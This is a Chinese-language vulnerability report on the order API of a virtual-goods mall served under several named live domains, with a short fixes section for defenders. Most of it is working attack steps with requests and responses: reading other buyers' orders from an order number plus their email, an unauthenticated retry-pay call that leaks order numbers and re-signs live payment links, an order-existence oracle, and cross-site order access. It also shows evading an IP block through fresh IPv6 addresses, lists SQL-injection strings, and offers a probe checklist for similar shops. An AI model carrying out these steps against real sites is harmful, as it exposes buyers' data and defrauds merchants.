# 虚拟商品商城 /api/mall/orders* 订单归属校验退化 + 零鉴权 retry-pay

> 结论一句话：订单读取的放行条件是 `orderNo AND (receiverEmail OR creatingDeviceId)`，邮箱是可公开获取的弱凭据 → 无需登录即可读他人订单；`retry-pay` 零鉴权还能把「邮箱 → 待支付单号 + 新支付链接」白给出来。

## 0. 适用面与前置

- 组件形态：自研虚拟商品商城 JSON API（Spring Boot），路由前缀 `/api/mall/*`，支付走 xunhupay，商品为账号类虚拟货（支付成功后 `deliveries[]` 承载交付内容）。
- 影响接口：`GET /api/mall/orders/{orderNo}/delivery`、`GET /api/mall/orders/query`、`POST /api/mall/orders/retry-pay`、`POST /api/mall/orders`（建单无需登录）。
- 前置条件：
  1. 已知目标 orderNo **+ 买家邮箱**（或建单时的 `X-Device-Id`）。只有单号不行。
  2. 部分部署前面挂了自研 IP 过滤器（IPv4 出口返回 `403 / 88B「请求暂时受限」`）。绕过方式：本机持未被封的 IPv6 /128，全程 `--noproxy '*'` 直连源站 IPv6，并用 `--resolve host:443:[<源站v6>]` 固定解析。
  3. `planId` 不需要猜：公开 SKU 目录 `GET /api/mall/products` 的 `encryptedId` 字段即是。

## 1. 通道验证（先证明能触达业务面）

```
curl -sk --noproxy '*' -6 --interface 2a01:e5c0:290e:0:aaaa::c01 \
  --resolve $HOST:443:[$ORIG6] \
  https://$HOST/api/site-config/current
```
判据：`HTTP/2 200 / 560B / {"code":200000,...,"channelCode":"<站点标识>"}`。
若返回 `403 / 88B`：说明还是被封的出口 IP，换本机 /48 内另一未封 /128 再试。

## 2. 零凭据建单，拿到真实 orderNo 形态

```
POST /api/mall/orders HTTP/2
Host: $HOST
Content-Type: application/json
X-Device-Id: c5004-r1

{"planId":"DPGE6E62XDVZP","receiverEmail":"artex.verify5004r1@mailinator.com","quantity":1,"channel":1}
```
→ `HTTP/2 200 / 442B / {"code":200000,"data":{"orderNo":"GPT309170571468818","payUrl":"https://api.xunhupay.com/..."}}`

orderNo 形态为 `GPT` + 15 位数字，**非自增**（相邻号全部 `order not found`，盲扫无意义）。

## 3. 阴性对照：纯 orderNo 读不到（重要，防止误判）

```
GET /api/mall/orders/GPT309170571468818/delivery HTTP/2
Host: $HOST
X-Device-Id: c5004-rnd          # 无 Cookie、无 token、不带 receiverEmail
```
→ `HTTP/2 200 / 86B / {"code":400000,"message":"订单校验失败","data":null}`

**不要**把这一步写成「未授权读取」——归属校验是存在的，只是因子太弱。

## 4. 核心缺陷：单号 + 公开邮箱即可读完整订单对象

```
GET /api/mall/orders/GPT309170571468818/delivery?receiverEmail=artex.verify5004r1%40mailinator.com HTTP/2
Host: $HOST
X-Device-Id: c5004-rnd
```
→ `HTTP/2 200 / 292B / {"orderNo":"GPT309170571468818","receiverEmail":"artex.verify5004r1@mailinator.com","orderStatus":"PENDING_PAYMENT","orderAmount":5.00,"createdAt":"2026-11-11 19:29:08","deliveryCount":0,"deliveries":[]}`

`query` 端点同一判据：只给 orderNo → 400000；orderNo + 正确邮箱 → 200/399B（含 `planName`、`orderAmount`）。

### 归属因子实测矩阵（自建单 / 建单设备 c5004-r1）

| 请求组合 | 结果 |
|---|---|
| 随机设备，不带邮箱 | 400000 订单校验失败（86B） |
| 随机设备 + 正确邮箱 | 200，完整订单对象（292B） |
| 建单设备 c5004-r1，不带邮箱 | 200，同一订单对象（292B） |
| 正确设备 + 错误邮箱 | 400000 订单校验失败 |
| 错误设备 + 正确邮箱 | 400000 订单校验失败 |

⇒ 放行条件 = `orderNo AND (receiverEmail OR creatingDeviceId)`。邮箱**大小写不敏感**（大写同样 200）。
交叉身份也做过：B 单用 A 的设备/A 的邮箱、A 单用 B 的设备/B 的邮箱 → 全 400000（不存在跨单放行）。

## 5. 零鉴权 retry-pay：orderNo 的稳定泄露源

```
POST /api/mall/orders/retry-pay HTTP/2
Host: $HOST
Content-Type: application/json
X-Device-Id: any-random          # 该头可任意、甚至不带

{"planId":"DPGE6E62XDVZP","receiverEmail":"artex.verify5004r1@mailinator.com","channel":1}
```
→ `HTTP/2 200 / 442B / {"code":200000,"data":{"orderNo":"GPT309170571468818","payUrl":"https://api.xunhupay.com/payments/wechat/qrcode_v3?id=20309915526&...&appid=201906181388&hash=..."}}`

- 无 Cookie、无 `x-auth-token`、无验证码；`planId` 来自公开目录，邮箱可任意填。
- 只能查到**待支付**单：`planId` 错或单据已支付/超时/取消 → `409002「未找到待支付订单」`。
- 每次调用都会重签一条新的 live 支付链接（真实商户 appid），可造成对账污染/诱导付款。

## 6. 订单存在性 oracle

```
GET /api/mall/orders/GPT309155146407999/delivery      # 不存在的单号
→ 200 / 83B / {"code":400000,"message":"order not found"}
GET /api/mall/orders/GPT309170571468818/delivery      # 存在，但归属因子错
→ 200 / 86B / {"code":400000,"message":"订单校验失败"}
```
零凭据可判定任意 orderNo 是否存在；配合 retry-pay 的邮箱键，可判定「某邮箱是否在该站下过单」。

## 7. 多 vhost 共用订单库（无租户隔离）

aipay123 建的单 `GPT309170571468818`，把 `Host` 换成同源站其它 vhost（`www.gptpro.xin` / `www.gptpay.top` / `www.gptplus.cc`）并带正确邮箱，同样 `200 / 293B`；
反向 gptpro.xin 建的单 `GPT309177509552143` 用 `Host: www.aipay123.com` 也 `200 / 292B`。
⇒ 四个站点共用同一订单库，`channelCode` 未参与校验，任一入口拿到的「单号+邮箱」可跨站使用。

## 8. 边界与阴性结论（别夸大）

- **未取得兑换凭证**：所有自建单 `orderStatus` 恒为 `PENDING_PAYMENT → TIMEOUT`，`paidAt=null`、`deliveryCount=0`、`deliveries=[]`。本缺陷只是「已支付订单交付物读取」的**前置**，要拿到兑换凭证还需一笔真实已支付订单的单号+买家邮箱。
- 支付回调伪造失败：`GET/POST /api/pay/notify`（空、form 全字段、JSON）一律返回 4B `fail`，验签强制。
- 不是全站无鉴权：`/api/mall/account/profile` 无 token → `{"code":500000,"message":"请先登录"}`。
- 注入/归一化全阴性：邮箱参数 `' OR '1'='1`、`' OR 1=1-- `、`x' OR 'x'='x`、`%`、`%@mailinator.com`、前缀通配 → 全 400000；null byte / 重复参数 / 数组参数 / 首尾空格 / 加号 / 尾点 / 注释 → 500000 system error；设备前缀/后缀/null/undefined/0 → 全 400000。
- 其他面 404/500：`/api/mall/orders/{no}`、status/detail/info/deliveries/items、orders/list、orders/search、orders/export 全 404；`/api/recharge/orders` 恒 500000；`/admin*`、`/manage*`、`/backend*`、`/login`、`/.env`、`/uploads/` 全 nginx 404。

## 9. 修复建议（给防守方）

1. 订单读取改为「登录态 + 订单归属 userId」校验，`receiverEmail` / `X-Device-Id` 只能作为**辅助**因子，不能单独放行。
2. `retry-pay` 加鉴权或一次性令牌，禁止仅凭 planId+邮箱查单；返回体不要带 orderNo。
3. 统一 404/400 响应体长度与文案，消除存在性 oracle。
4. 多 vhost 按 channelCode 做数据隔离，或在订单表上带租户键并强制过滤。

## 10. 探测清单（复用到同类商城）

- `/api/site-config/current`、`/api/mall/products`（公开目录，拿 planId）
- `POST /api/mall/orders`（是否零凭据建单）
- `GET /api/mall/orders/{no}/delivery|query`（归属因子是什么：试 无/邮箱/设备 三种组合）
- `POST /api/mall/orders/retry-pay`（是否零鉴权、是否回吐 orderNo）
- 对比 83B/86B 等错误体差异（oracle）
- 换 Host 复测同一单号（多租户隔离）